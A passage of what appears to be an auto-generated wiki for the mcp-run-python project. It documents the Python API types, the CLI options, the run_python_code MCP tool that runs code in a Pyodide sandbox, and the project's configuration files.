LogHandler = Callable[[LoggingLevel, str], None]
```

Where `LoggingLevel` is defined as:
```python
LoggingLevel = Literal['debug', 'info', 'notice', 'warning', 'error', 'critical', 'alert', 'emergency']
```

**Usage:** 
- `deps_log_handler` parameter: receives logs during dependency installation
- `log_handler` parameter in `code_sandbox()`: receives logs during both installation and execution

**Definitions:** [mcp_run_python/main.py:17-19]()

#### Mode

Type alias for server transport modes.

```python
Mode = Literal['stdio', 'streamable_http', 'streamable_http_stateless', 'example']
```

**Values:**
- `'stdio'`: Standard input/output transport for local process communication
- `'streamable_http'`: HTTP transport with stateful sessions and server-to-client notifications
- `'streamable_http_stateless'`: HTTP transport without session state
- `'example'`: Special mode for running examples (not typically used in production)

**Definition:** [mcp_run_python/main.py:18]()

### Type System Diagram

```mermaid
graph TB
    subgraph "Function Parameters"
        CodeSandboxParams["code_sandbox()<br/>dependencies: list[str] | None<br/>log_handler: LogHandler | None<br/>allow_networking: bool"]
        PrepEnvParams["prepare_deno_env()<br/>mode: Mode<br/>http_port: int | None<br/>dependencies: list[str] | None<br/>return_mode: 'json' | 'xml'<br/>deps_log_handler: LogHandler | None<br/>allow_networking: bool"]
        RunServerParams["run_mcp_server()<br/>(same as prepare_deno_env)<br/>+ verbose: bool"]
    end
    
    subgraph "Return Types"
        CodeSandboxRet["CodeSandbox<br/>eval() -> RunSuccess | RunError"]
        PrepEnvRet["Iterator[DenoEnv]"]
        RunServerRet["int (exit code)"]
    end
    
    subgraph "Type Aliases"
        LogHandlerType["LogHandler<br/>Callable[[LoggingLevel, str], None]"]
        LoggingLevelType["LoggingLevel<br/>'debug' | 'info' | 'notice' | 'warning'<br/>| 'error' | 'critical' | 'alert' | 'emergency'"]
        ModeType["Mode<br/>'stdio' | 'streamable_http'<br/>| 'streamable_http_stateless' | 'example'"]
        JsonDataType["JsonData<br/>str | bool | int | float | None<br/>| list[JsonData] | dict[str, JsonData]"]
    end
    
    subgraph "Data Structures"
        DenoEnvStruct["DenoEnv<br/>cwd: Path<br/>args: list[str]"]
        RunSuccessStruct["RunSuccess (TypedDict)<br/>status: 'success'<br/>output: list[str]<br/>return_value: JsonData"]
        RunErrorStruct["RunError (TypedDict)<br/>status: 'install-error' | 'run-error'<br/>output: list[str]<br/>error: str"]
    end
    
    CodeSandboxParams -->|"uses"| LogHandlerType
    PrepEnvParams -->|"uses"| ModeType
    PrepEnvParams -->|"uses"| LogHandlerType
    RunServerParams -->|"uses"| ModeType
    RunServerParams -->|"uses"| LogHandlerType
    
    CodeSandboxRet -->|"returns"| RunSuccessStruct
    CodeSandboxRet -->|"returns"| RunErrorStruct
    PrepEnvRet -->|"yields"| DenoEnvStruct
    
    LogHandlerType -->|"uses"| LoggingLevelType
    RunSuccessStruct -->|"uses"| JsonDataType
```

Sources: [mcp_run_python/main.py:17-19](), [mcp_run_python/code_sandbox.py:12-25]()

## Internal Helper Functions

While not part of the public API, these internal functions are referenced by the public interface and may be relevant for understanding implementation details.

### _deno_install_args

Constructs command-line arguments for dependency installation phase.

**Signature:** `_deno_install_args(dependencies: list[str] | None = None) -> list[str]`

**Returns:** Arguments list starting with `['run', '--allow-net', '--allow-read=./node_modules', '--allow-write=./node_modules', ...]` followed by `'noop'` mode and optional `--deps` flag.

**Implementation:** [mcp_run_python/main.py:165-177]()

### _deno_run_args

Constructs command-line arguments for the main server execution phase.

**Signature:** 
```python
_deno_run_args(
    mode: Mode,
    *,
    http_port: int | None = None,
    dependencies: list[str] | None = None,
    return_mode: Literal['json', 'xml'] = 'xml',
    allow_networking: bool = True,
) -> list[str]
```

**Returns:** Arguments list starting with `['run']`, followed by network/read permissions, the mode, return mode flag, and optional port/deps flags.

**Key Difference from Install Args:** 
- Excludes write permissions to `node_modules` (read-only access for security)
- Conditionally includes `--allow-net` based on `allow_networking` parameter
- Includes mode and port-specific arguments

**Implementation:** [mcp_run_python/main.py:180-205]()

### _asyncify

Generic utility function for wrapping synchronous functions in async executors.

**Signature:** `async def _asyncify(func: Callable[P, T], *args: P.args, **kwargs: P.kwargs) -> T`

**Usage:** Wraps the synchronous `prepare_deno_env()` context manager to create the async variant.

**Implementation:** [mcp_run_python/main.py:212-213]()

Sources: [mcp_run_python/main.py:165-213]()

## Module Exports

The public API is explicitly controlled through [mcp_run_python/\_\_init\_\_.py](), which exports:

```python
__all__ = (
    '__version__',
    'prepare_deno_env',
    'run_mcp_server',
    'code_sandbox',
    'async_prepare_deno_env'
)
```

All other symbols (helper functions, type aliases, internal classes) are considered private implementation details and may change between versions.

**Version Information:** The `__version__` attribute is populated from package metadata using `importlib.metadata.version('mcp_run_python')`.

Sources: [mcp_run_python/\_\_init\_\_.py:1-10]()

---

# Page: CLI Reference

# CLI Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/_cli.py](mcp_run_python/_cli.py)

</details>



This page provides complete documentation for the `mcp-run-python` command-line interface. It covers all available arguments, execution modes, and their behavior.

For programmatic usage of mcp-run-python from Python code, see [Python API](#8.1). For higher-level usage patterns and integration examples, see [Usage Patterns](#3).

---

## Command Syntax

The basic command syntax for mcp-run-python is:

```bash
mcp-run-python [OPTIONS] MODE
```

Where `MODE` is one of: `stdio`, `streamable-http`, `streamable-http-stateless`, or `example`.

The CLI can be invoked in several ways:

```bash
# Direct invocation (if installed)
mcp-run-python stdio

# Using uvx (recommended for one-off usage)
uvx mcp-run-python stdio

# Using uv run (in a project with mcp-run-python as dependency)
uv run mcp-run-python stdio
```

**Sources:** [mcp_run_python/_cli.py:18-36](), [README.md:56-59]()

---

## CLI Argument Processing Flow

```mermaid
graph TD
    CLI["cli()"]
    CLILogic["cli_logic(args_list)"]
    Parser["argparse.ArgumentParser"]
    ParseArgs["parser.parse_args()"]
    
    VersionCheck{"args.version?"}
    ModeCheck{"args.mode?"}
    
    ShowVersion["Print version & exit"]
    ConfigureLogging["Configure logging<br/>(DEBUG if --verbose)"]
    ParseDeps["Parse --deps string<br/>into list"]
    RunServer["run_mcp_server()"]
    Error["parser.error()"]
    
    CLI --> CLILogic
    CLILogic --> Parser
    Parser --> ParseArgs
    ParseArgs --> VersionCheck
    
    VersionCheck -->|Yes| ShowVersion
    VersionCheck -->|No| ModeCheck
    
    ModeCheck -->|Yes| ConfigureLogging
    ModeCheck -->|No| Error
    
    ConfigureLogging --> ParseDeps
    ParseDeps --> RunServer
    
    RunServer --> ReturnCode["Return exit code"]
```

**CLI Argument Flow**

The diagram shows how command-line arguments flow from the CLI entry point through argument parsing to the server execution. The `cli()` function delegates to `cli_logic()`, which uses argparse for parsing, then conditionally invokes `run_mcp_server()` from the main module.

**Sources:** [mcp_run_python/_cli.py:12-60]()

---

## Execution Modes

The `mode` positional argument determines how the MCP server operates:

| Mode | Transport | Use Case | Network Access |
|------|-----------|----------|----------------|
| `stdio` | Standard I/O | Local subprocess communication | Configurable |
| `streamable-http` | HTTP | Remote or local HTTP server | Configurable |
| `example` | N/A (runs test code) | Validation and testing | Not applicable |

### stdio Mode

Runs the MCP server using the standard I/O transport, suitable for local subprocess communication.

```bash
mcp-run-python stdio
```

This mode:
- Reads MCP protocol messages from stdin
- Writes responses to stdout  
- Uses stderr for logging and diagnostics
- Suitable for use with MCP client libraries that spawn subprocesses

**Example with Pydantic AI:**
```bash
# In Python code, spawn as subprocess
server = MCPServerStdio('uvx', args=['mcp-run-python', 'stdio'])
```

**Sources:** [README.md:42-44](), [mcp_run_python/_cli.py:32-36]()

### streamable-http Mode

Runs the MCP server as an HTTP server using the Streamable HTTP transport.

```bash
mcp-run-python --port 8080 streamable-http
```

This mode:
- Starts an HTTP server on the specified port (default 3001)
- Supports stateful requests without requiring persistent connections
- Suitable for remote access or when multiple clients need to connect
- Does not use SSE (Server-Sent Events) for state management

**Sources:** [README.md:45-48](), [mcp_run_python/_cli.py:24]()

### example Mode

Runs a minimal test script to verify the installation is working correctly.

```bash
mcp-run-python --deps numpy example
```

This mode:
- Executes a built-in example Python script
- Useful for validating that Deno, Pyodide, and dependencies work correctly
- Requires appropriate dependencies to be installed via `--deps`
- Does not start an MCP server; simply runs test code and exits

**Sources:** [README.md:49-50]()

---

## Command-Line Arguments

### Optional Arguments

#### `--port PORT`

Specifies the TCP port number for the HTTP server when using `streamable-http` mode.

**Type:** Integer  
**Default:** 3001  
**Applies to:** `streamable-http` mode only

```bash
mcp-run-python --port 8080 streamable-http
```

**Sources:** [mcp_run_python/_cli.py:24]()

#### `--deps DEPENDENCIES` / `--dependencies DEPENDENCIES`

Comma-separated list of Python package dependencies to install before code execution.

**Type:** String (comma-separated)  
**Default:** Empty list  
**Alias:** `--dependencies`

Dependencies are installed during the environment preparation phase using micropip. The installation happens in a separate Deno process with write permissions to ensure the sandbox remains isolated during execution.

```bash
# Single dependency
mcp-run-python --deps numpy stdio

# Multiple dependencies
mcp-run-python --deps numpy,pandas,matplotlib stdio
```

For details on how dependencies are installed securely, see [Dependency Installation Security](#6.3).

**Sources:** [mcp_run_python/_cli.py:25](), [mcp_run_python/_cli.py:49](), [README.md:50]()

#### `--disable-networking`

Disables network access during Python code execution.

**Type:** Boolean flag  
**Default:** False (networking enabled by default)

When this flag is set, the Pyodide environment will block all network operations during code execution. The dependency installation phase still has network access to download packages.

```bash
mcp-run-python --disable-networking stdio
```

For details on network isolation, see [Networking Control](#6.2).

**Sources:** [mcp_run_python/_cli.py:27-28](), [mcp_run_python/_cli.py:52]()

#### `--verbose`

Enables verbose debug logging to stderr.

**Type:** Boolean flag  
**Default:** False (INFO level logging)

When enabled, sets the logging level to DEBUG, providing detailed information about:
- Deno environment preparation
- Dependency installation progress
- MCP protocol message handling
- Pyodide initialization

```bash
mcp-run-python --verbose stdio
```

The logging configuration is set up at [mcp_run_python/_cli.py:43-47]():

**Sources:** [mcp_run_python/_cli.py:29](), [mcp_run_python/_cli.py:43-47]()

#### `--version`

Displays the version number and exits immediately.

**Type:** Boolean flag

```bash
mcp-run-python --version
# Output: mcp-run-python 0.1.0
```

**Sources:** [mcp_run_python/_cli.py:30](), [mcp_run_python/_cli.py:39-41]()

### Positional Arguments

#### `mode`

**Required** (unless `--version` is used)  
**Choices:** `stdio`, `streamable-http`, `example`

Determines the execution mode as described in the [Execution Modes](#execution-modes) section above.

**Sources:** [mcp_run_python/_cli.py:32-36]()

---

## Argument Processing and Delegation

```mermaid
graph LR
    subgraph "CLI Layer"
        Args["CLI Arguments"]
    end
    
    subgraph "Parsing Layer"
        Port["--port → http_port"]
        Deps["--deps → dependencies[]"]
        DisableNet["--disable-networking → allow_networking"]
        Verbose["--verbose → log level"]
        Mode["mode → transport mode"]
    end
    
    subgraph "Execution Layer"
        RunServer["run_mcp_server()"]
    end
    
    Args --> Port
    Args --> Deps
    Args --> DisableNet
    Args --> Verbose
    Args --> Mode
    
    Port --> RunServer
    Deps --> RunServer
    DisableNet --> RunServer
    Mode --> RunServer
    Verbose --> LogConfig["logging.basicConfig()"]
```

**Argument Transformation**

This diagram shows how CLI arguments are transformed and passed to the underlying execution functions. Note that `--disable-networking` is inverted to `allow_networking` when passed to `run_mcp_server()`.

The transformation logic is implemented at [mcp_run_python/_cli.py:49-56]():

```python
deps: list[str] = args.deps.split(',') if args.deps else []
return_code = run_mcp_server(
    args.mode.replace('-', '_'),  # 'streamable-http' → 'streamable_http'
    allow_networking=not args.disable_networking,  # Inverted boolean
    http_port=args.port,
    dependencies=deps,  # Parsed from comma-separated string
    deps_log_handler=deps_log_handler,
)
```

**Sources:** [mcp_run_python/_cli.py:49-56]()

---

## Usage Examples

### Basic Stdio Server

```bash
mcp-run-python stdio
```

Starts an MCP server listening on stdin/stdout with networking enabled and no pre-installed dependencies.

### Stdio Server with Dependencies

```bash
mcp-run-python --deps numpy,pandas stdio
```

Installs numpy and pandas before starting the server.

### HTTP Server on Custom Port

```bash
mcp-run-python --port 8080 streamable-http
```

Starts an HTTP server on port 8080 instead of the default 3001.

### Secure Execution with No Network Access

```bash
mcp-run-python --disable-networking --deps scipy stdio
```

Installs scipy but disables network access during code execution.

### Verbose Debugging

```bash
mcp-run-python --verbose --deps matplotlib stdio
```

Shows detailed DEBUG-level logs during dependency installation and server operation.

### Validation Test

```bash
mcp-run-python --deps numpy example
```

Runs the built-in example to verify the installation works correctly with numpy.

**Sources:** [README.md:34-50]()

---

## Logging Output

The CLI configures Python's standard logging module to output to stderr. This ensures logging messages don't interfere with the MCP protocol on stdout (in stdio mode).

### Logging Levels

| Verbosity | Log Level | Messages Shown |
|-----------|-----------|----------------|
| Default | INFO | Important status messages, errors |
| `--verbose` | DEBUG | Detailed diagnostic information |

### Log Message Format

Log messages use a simple format: `%(message)s` without timestamps or logger names, as configured at [mcp_run_python/_cli.py:43-47]().

### Dependency Installation Logs

A specialized logger `mcp-run-python-install` handles messages from the dependency installation phase. These messages are prefixed with `install:` and dispatched to the appropriate log level via the `deps_log_handler` function at [mcp_run_python/_cli.py:62-72]().

**Sources:** [mcp_run_python/_cli.py:43-47](), [mcp_run_python/_cli.py:62-72]()

---

## Exit Codes

The CLI returns the following exit codes:

| Exit Code | Meaning |
|-----------|---------|
| 0 | Success (including `--version`) |
| Non-zero | Error during server execution |

The exit code is determined by the return value from `run_mcp_server()`, which propagates the Deno process exit code.

**Sources:** [mcp_run_python/_cli.py:13](), [mcp_run_python/_cli.py:50-57]()

---

## Integration with run_mcp_server

```mermaid
graph TB
    CLI["cli_logic()"]
    
    subgraph "Argument Processing"
        ParseMode["Parse mode string"]
        ParseDeps["Split --deps by comma"]
        InvertNet["Invert --disable-networking"]
    end
    
    subgraph "main.py"
        RunServer["run_mcp_server()"]
        PrepareEnv["prepare_deno_env()"]
        SpawnDeno["Spawn Deno subprocess"]
    end
    
    CLI --> ParseMode
    CLI --> ParseDeps
    CLI --> InvertNet
    
    ParseMode --> RunServer
    ParseDeps --> RunServer
    InvertNet --> RunServer
    
    RunServer --> PrepareEnv
    PrepareEnv --> SpawnDeno
    
    SpawnDeno --> ExitCode["Return exit code"]
```

**CLI to Server Execution Flow**

The CLI delegates to `run_mcp_server()` after processing arguments. The mode string is transformed from kebab-case to snake_case (`streamable-http` → `streamable_http`), dependencies are parsed from a comma-separated string to a list, and the `--disable-networking` flag is inverted to `allow_networking`.

For complete documentation of `run_mcp_server()` and related functions, see [Python API](#8.1).

**Sources:** [mcp_run_python/_cli.py:49-57]()

---

# Page: MCP Tools Reference

# MCP Tools Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)

</details>



This page documents the MCP tools exposed by the mcp-run-python server. For information about the Python API to interact with these tools, see [Python API](#8.1). For CLI usage, see [CLI Reference](#8.2).

The mcp-run-python server exposes a single MCP tool called `run_python_code` that executes Python code in a sandboxed Pyodide environment and returns structured results.

## Tool Overview

The `run_python_code` tool is the sole interface exposed by the MCP server. It accepts Python code as a string, executes it in an isolated WebAssembly environment, and returns stdout, stderr, and the final expression value.

```mermaid
graph TB
    Client["MCP Client"]
    Tool["run_python_code Tool"]
    RunCode["RunCode.run()"]
    Pyodide["Pyodide Runtime"]
    
    Client -->|"call_tool()"| Tool
    Tool -->|"python_code<br/>global_variables"| RunCode
    RunCode -->|"Execute in sandbox"| Pyodide
    Pyodide -->|"stdout, stderr<br/>return_value"| RunCode
    RunCode -->|"Result object"| Tool
    Tool -->|"XML/JSON response"| Client
```

**Sources:** [mcp_run_python/deno/src/main.ts:89-119]()

## Tool Registration

The tool is registered in the MCP server during initialization:

**Tool Name:** `run_python_code`

**Tool Title:** "Run Python code"

**Tool Description:**
```
Tool to execute Python code and return stdout, stderr, and return value.

The code may be async, and the value on the last line will be returned as the return value.

The code will be executed with Python 3.13.
```

**Sources:** [mcp_run_python/deno/src/main.ts:60-121]()

## Input Schema

The tool accepts two parameters via its JSON Schema:

| Parameter | Type | Required | Default | Description |
|-----------|------|----------|---------|-------------|
| `python_code` | string | Yes | - | Python code to execute |
| `global_variables` | object | No | `{}` | Map of global variables available during code execution |

### Schema Definition

```json
{
  "type": "object",
  "properties": {
    "python_code": {
      "type": "string",
      "description": "Python code to run"
    },
    "global_variables": {
      "type": "object",
      "additionalProperties": {},
      "default": {},
      "description": "Map of global variables in context when the code is executed"
    }
  },
  "required": ["python_code"],
  "additionalProperties": false,
  "$schema": "http://json-schema.org/draft-07/schema#"
}
```

**Sources:** [mcp_run_python/deno/src/main.ts:94-100](), [tests/test_mcp_servers.py:84-100]()

## Return Format

The tool returns results as `TextContent` in either XML or JSON format, controlled by the `--return-mode` flag (defaults to XML).

### XML Format (Default)

```mermaid
graph LR
    Result["Result Object"]
    XML["XML Response"]
    
    Result -->|"status"| Status["&lt;status&gt;"]
    Result -->|"stdout"| Output["&lt;output&gt;"]
    Result -->|"stderr/error"| Error["&lt;error&gt;"]
    Result -->|"return value"| Return["&lt;return_value&gt;"]
    
    Status --> XML
    Output --> XML
    Error --> XML
    Return --> XML
```

#### Success Response

```xml
<status>success</status>
<output>
stdout content here
</output>
<return_value>
return value serialized as JSON
</return_value>
```

#### Error Response

```xml
<status>run-error</status>
<error>
Traceback (most recent call last):
  File "main.py", line 1, in <module>
    print(unknown)
          ^^^^^^^
NameError: name 'unknown' is not defined

</error>
```

**Sources:** [mcp_run_python/deno/src/main.ts:116](), [tests/test_mcp_servers.py:113-175]()

### JSON Format

When `--return-mode json` is specified, results are returned as JSON:

#### Success Response

```json
{
  "status": "success",
  "output": "stdout content here\n",
  "return_value": "return value serialized as JSON"
}
```

#### Error Response

```json
{
  "status": "run-error",
  "error": "Traceback (most recent call last):\n  File \"main.py\", line 1, in <module>\n    print(unknown)\n          ^^^^^^^\nNameError: name 'unknown' is not defined\n\n"
}
```

**Sources:** [mcp_run_python/deno/src/main.ts:112-117](), [mcp_run_python/deno/src/runCode.ts]()

## Response Fields

| Field | Type | Present When | Description |
|-------|------|-------------|-------------|
| `status` | string | Always | Either `"success"` or `"run-error"` |
| `output` | string | When stdout is non-empty | Content written to stdout during execution |
| `error` | string | When execution fails | Traceback and error message |
| `return_value` | string | When status is success | JSON serialization of the final expression value |

**Sources:** [tests/test_mcp_servers.py:113-175]()

## Usage Examples

### Basic Code Execution

**Input:**
```json
{
  "python_code": "x = 4\nprint(f'{x=}')\nx"
}
```

**Output (XML):**
```xml
<status>success</status>
<output>
x=4
</output>
<return_value>
4
</return_value>
```

### Using Dependencies

**Input (with numpy dependency):**
```json
{
  "python_code": "import numpy\nnumpy.array([1, 2, 3])"
}
```

**Output (XML):**
```xml
<status>success</status>
<return_value>
[
  1,
  2,
  3
]
</return_value>
```

### Error Handling

**Input:**
```json
{
  "python_code": "print(unknown)"
}
```

**Output (XML):**
```xml
<status>run-error</status>
<error>
Traceback (most recent call last):
  File "main.py", line 1, in <module>
    print(unknown)
          ^^^^^^^
NameError: name 'unknown' is not defined

</error>
```

**Sources:** [tests/test_mcp_servers.py:103-193]()

## Global Variables

The `global_variables` parameter allows injecting values into the Python execution context:

```mermaid
graph LR
    Input["Tool Input"]
    Context["Python Execution Context"]
    Code["Python Code"]
    
    Input -->|"global_variables: {}"| GV["Global Variables Dict"]
    GV -->|"Inject before execution"| Context
    Input -->|"python_code"| Code
    Code -->|"Execute in"| Context
    Context -->|"Variables available"| Code
```

### Example with Global Variables

**Tool Invocation:**
```python
await mcp_session.call_tool('run_python_code', {
    'python_code': 'result = x + y\nresult',
    'global_variables': {
        'x': 10,
        'y': 20
    }
})
```

**Execution Context:**
- Variable `x` is set to `10`
- Variable `y` is set to `20`
- Code executes with these variables available
- Returns `30`

**Sources:** [mcp_run_python/deno/src/main.ts:96-98](), [mcp_run_python/deno/src/main.ts:101-111]()

## Async Code Support

The tool supports async Python code. The last expression can be an awaitable, and it will be properly awaited:

### Async Example

**Input:**
```json
{
  "python_code": "import asyncio\n\nasync def fetch():\n    await asyncio.sleep(0.1)\n    return 'done'\n\nawait fetch()"
}
```

The tool automatically detects and handles async code execution.

**Sources:** [mcp_run_python/deno/src/main.ts:77-79]()

## Tool Invocation Flow

```mermaid
sequenceDiagram
    participant Client as "MCP Client"
    participant Server as "MCP Server<br/>(main.ts)"
    participant Handler as "Tool Handler<br/>(registerTool)"
    participant RunCode as "RunCode.run()"
    participant Pyodide as "Pyodide Runtime"
    participant Formatter as "asXml() / asJson()"
    
    Client->>Server: "call_tool('run_python_code', params)"
    Server->>Handler: "Dispatch to handler"
    Handler->>RunCode: "run(deps, logger, code, globals, useJson)"
    RunCode->>Pyodide: "Execute Python code"
    Pyodide->>Pyodide: "Capture stdout/stderr"
    Pyodide->>Pyodide: "Evaluate expressions"
    Pyodide-->>RunCode: "Result object"
    RunCode-->>Handler: "Return result"
    Handler->>Formatter: "Format result (XML/JSON)"
    Formatter-->>Handler: "Formatted text"
    Handler->>Server: "TextContent response"
    Server-->>Client: "Return to client"
```

**Sources:** [mcp_run_python/deno/src/main.ts:101-118]()

## Logging Integration

The tool integrates with MCP's logging protocol. During execution, the Pyodide runtime can emit log messages that are forwarded to the client if the log level is appropriate:

```mermaid
graph TB
    RunCode["RunCode.run()"]
    LogCallback["Log Callback Function"]
    LogLevel["setLogLevel Check"]
    SendLog["server.sendLoggingMessage()"]
    Client["MCP Client"]
    
    RunCode -->|"Emit log (level, data)"| LogCallback
    LogCallback -->|"Compare levels"| LogLevel
    LogLevel -->|"If level >= setLogLevel"| SendLog
    SendLog -->|"Forward log message"| Client
```

### Log Levels

The tool respects the MCP logging levels set by the client via `SetLevelRequestSchema`:
- `debug`
- `info`
- `notice`
- `warning`
- `error`
- `critical`
- `alert`
- `emergency`

Only messages at or above the configured level are sent to the client.

**Sources:** [mcp_run_python/deno/src/main.ts:82-114](), [mcp_run_python/deno/src/main.ts:304-313]()

## Python Runtime Details

| Property | Value |
|----------|-------|
| Python Version | 3.13 |
| Runtime | Pyodide (WebAssembly) |
| Isolation | Process-level sandbox via WASM |
| File System Access | No access to host filesystem |
| Network Access | Controlled by `--allow-networking` flag |
| Standard Library | Full Python standard library available |
| Package Installation | Via micropip during environment preparation |

**Sources:** [mcp_run_python/deno/src/main.ts:79]()

## Code Execution Model

```mermaid
graph TB
    Input["Python Code String"]
    Parse["Parse and Compile"]
    Globals["Inject Global Variables"]
    Execute["Execute in Pyodide"]
    LastExpr["Evaluate Last Expression"]
    Capture["Capture stdout/stderr"]
    Return["Build Result Object"]
    
    Input --> Parse
    Parse --> Globals
    Globals --> Execute
    Execute --> Capture
    Execute --> LastExpr
    Capture --> Return
    LastExpr --> Return
```

The code execution follows these steps:

1. **Input Reception**: The `python_code` string and optional `global_variables` are received
2. **Environment Preparation**: Dependencies are installed (if not already cached)
3. **Context Setup**: Global variables are injected into the Python namespace
4. **Execution**: Code is executed in Pyodide with stdout/stderr capture
5. **Return Value**: The value of the last expression is captured and JSON-serialized
6. **Result Formatting**: Results are formatted as XML or JSON and returned to the client

**Sources:** [mcp_run_python/deno/src/main.ts:101-118](), [mcp_run_python/deno/src/runCode.ts]()

## Testing the Tool

The tool can be tested using the MCP Python SDK:

```python
from mcp import ClientSession
from mcp.client.stdio import stdio_client

async with stdio_client(server_params) as (read, write):
    async with ClientSession(read, write) as session:
        await session.initialize()
        result = await session.call_tool(
            'run_python_code',
            {'python_code': 'import numpy\nnumpy.array([1, 2, 3])'}
        )
```

**Sources:** [tests/test_mcp_servers.py:75-193]()

---

# Page: Configuration

# Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/deno/deno.jsonc](mcp_run_python/deno/deno.jsonc)
- [pyproject.toml](pyproject.toml)

</details>



This page provides an overview of all configuration files in the mcp-run-python project and how they affect system behavior. Configuration is split between Python-side settings ([pyproject.toml]()) and Deno-side settings ([deno.jsonc]()). For detailed information about specific configuration files, see [Python Configuration](#9.1) and [Deno Configuration](#9.2).

## Configuration File Overview

The mcp-run-python project uses two primary configuration files:

| Configuration File | Language | Purpose | Location |
|-------------------|----------|---------|----------|
| `pyproject.toml` | Python | Build system, dependencies, tooling, CLI entrypoint | Repository root |
| `deno.jsonc` | Deno/TypeScript | Deno runtime, imports, tasks, compiler options | `mcp_run_python/deno/` |

These configuration files control different aspects of the system lifecycle:

```mermaid
graph TB
    subgraph "Configuration Files"
        PyProject["pyproject.toml<br/>(Python)"]
        DenoConfig["deno.jsonc<br/>(Deno)"]
    end
    
    subgraph "Build Time"
        BuildSystem["uv_build<br/>Build Backend"]
        Dependencies["Python Dependencies<br/>mcp>=1.13.1"]
        DevDeps["Development Tools<br/>ruff, basedpyright, pytest"]
        CodeQuality["Code Quality Rules<br/>ruff.lint, basedpyright"]
    end
    
    subgraph "Runtime"
        CLI["CLI Entrypoint<br/>mcp-run-python"]
        DenoRuntime["Deno Runtime<br/>main.ts"]
        Imports["NPM/JSR Imports<br/>@modelcontextprotocol/sdk<br/>pyodide"]
        CompilerOpts["TypeScript Compilation<br/>noUncheckedIndexedAccess"]
        Tasks["Development Tasks<br/>dev, lint, typecheck"]
    end
    
    PyProject --> BuildSystem
    PyProject --> Dependencies
    PyProject --> DevDeps
    PyProject --> CodeQuality
    PyProject --> CLI
    
    DenoConfig --> DenoRuntime
    DenoConfig --> Imports
    DenoConfig --> CompilerOpts
    DenoConfig --> Tasks
```

**Sources:** [pyproject.toml:1-91](), [mcp_run_python/deno/deno.jsonc:1-31]()

## Configuration Hierarchy

Configuration settings flow through the system in two distinct phases:

### Build-Time Configuration

Build-time configuration from `pyproject.toml` controls how the Python package is built and what dependencies are included:

```mermaid
graph LR
    subgraph "pyproject.toml Sections"
        BuildBackend["[build-system]<br/>uv_build>=0.8.10"]
        Project["[project]<br/>name, version, dependencies"]
        ToolUvBuild["[tool.uv.build-backend]<br/>module-name, source-exclude"]
        Scripts["[project.scripts]<br/>mcp-run-python entrypoint"]
    end
    
    subgraph "Build Process"
        UvBuild["uv build"]
        Wheel["Python Wheel<br/>mcp-run-python-*.whl"]
    end
    
    subgraph "Installation"
        Install["pip/uv install"]
        SitePackages["site-packages/<br/>mcp_run_python/"]
        CLICommand["mcp-run-python<br/>command"]
    end
    
    BuildBackend --> UvBuild
    Project --> UvBuild
    ToolUvBuild --> UvBuild
    UvBuild --> Wheel
    
    Wheel --> Install
    Install --> SitePackages
    Scripts --> CLICommand
    CLICommand --> SitePackages
```

**Sources:** [pyproject.toml:1-4](), [pyproject.toml:5-33](), [pyproject.toml:40-44](), [pyproject.toml:60-61]()

### Runtime Configuration

Runtime configuration from `deno.jsonc` controls how the Deno-based MCP server executes:

```mermaid
graph TB
    subgraph "deno.jsonc Sections"
        Exports["exports<br/>./src/main.ts"]
        Imports["imports<br/>@modelcontextprotocol/sdk<br/>pyodide"]
        CompilerOpts["compilerOptions<br/>noUncheckedIndexedAccess"]
        Tasks["tasks<br/>dev, lint, typecheck"]
    end
    
    subgraph "Runtime Behavior"
        MainEntry["main.ts Entry Point"]
        MCPSDKImport["MCP SDK Import<br/>npm:@modelcontextprotocol/sdk"]
        PyodideImport["Pyodide Import<br/>npm:pyodide@0.28.2"]
        TypeCheck["TypeScript Checking<br/>Strict Index Access"]
    end
    
    subgraph "Development Workflow"
        DenoRun["deno run -N -R -W"]
        DenoLint["deno lint"]
        DenoCheck["deno check src"]
    end
    
    Exports --> MainEntry
    Imports --> MCPSDKImport
    Imports --> PyodideImport
    CompilerOpts --> TypeCheck
    
    Tasks --> DenoRun
    Tasks --> DenoLint
    Tasks --> DenoCheck
    
    MainEntry --> DenoRun
```

**Sources:** [mcp_run_python/deno/deno.jsonc:5-7](), [mcp_run_python/deno/deno.jsonc:17-23](), [mcp_run_python/deno/deno.jsonc:8-10](), [mcp_run_python/deno/deno.jsonc:11-16]()

## Configuration Impact on System Components

The following diagram shows how configuration settings affect different system components:

```mermaid
graph TB
    subgraph "Python Configuration Impact"
        PyProjDeps["[project.dependencies]<br/>mcp>=1.13.1"]
        PyProjScripts["[project.scripts]<br/>mcp-run-python CLI"]
        RuffConfig["[tool.ruff]<br/>line-length=120<br/>target-version=py310"]
        BasedpyrightConfig["[tool.basedpyright]<br/>typeCheckingMode=strict"]
        DevDepsGroup["[dependency-groups]<br/>dev dependencies"]
    end
    
    subgraph "Affected Components"
        MCPLib["mcp library<br/>Used by main.py, code_sandbox.py"]
        CLIModule["_cli.py<br/>CLI implementation"]
        LintingRules["ruff linting<br/>Applied to all Python code"]
        TypeChecking["basedpyright<br/>Applied to build/, mcp_run_python/, tests/"]
        TestEnv["pytest environment<br/>With coverage>=7.10.6"]
    end
    
    PyProjDeps --> MCPLib
    PyProjScripts --> CLIModule
    RuffConfig --> LintingRules
    BasedpyrightConfig --> TypeChecking
    DevDepsGroup --> TestEnv
    
    subgraph "Deno Configuration Impact"
        DenoImports["imports<br/>@modelcontextprotocol/sdk<br/>pyodide@0.28.2"]
        DenoNodeModules["nodeModulesDir: auto"]
        DenoCompiler["compilerOptions<br/>noUncheckedIndexedAccess"]
        DenoFmt["fmt<br/>lineWidth=120<br/>singleQuote=true"]
    end
    
    subgraph "Deno Affected Components"
        MainTS["src/main.ts<br/>MCP server"]
        RunCodeTS["src/runCode.ts<br/>Pyodide wrapper"]
        NodeModulesDir["node_modules/<br/>NPM packages"]
        TSCompilation["TypeScript compiler<br/>Strict index checks"]
        DenoFormatter["deno fmt<br/>Code formatting"]
    end
    
    DenoImports --> MainTS
    DenoImports --> RunCodeTS
    DenoNodeModules --> NodeModulesDir
    DenoCompiler --> TSCompilation
    DenoFmt --> DenoFormatter
```

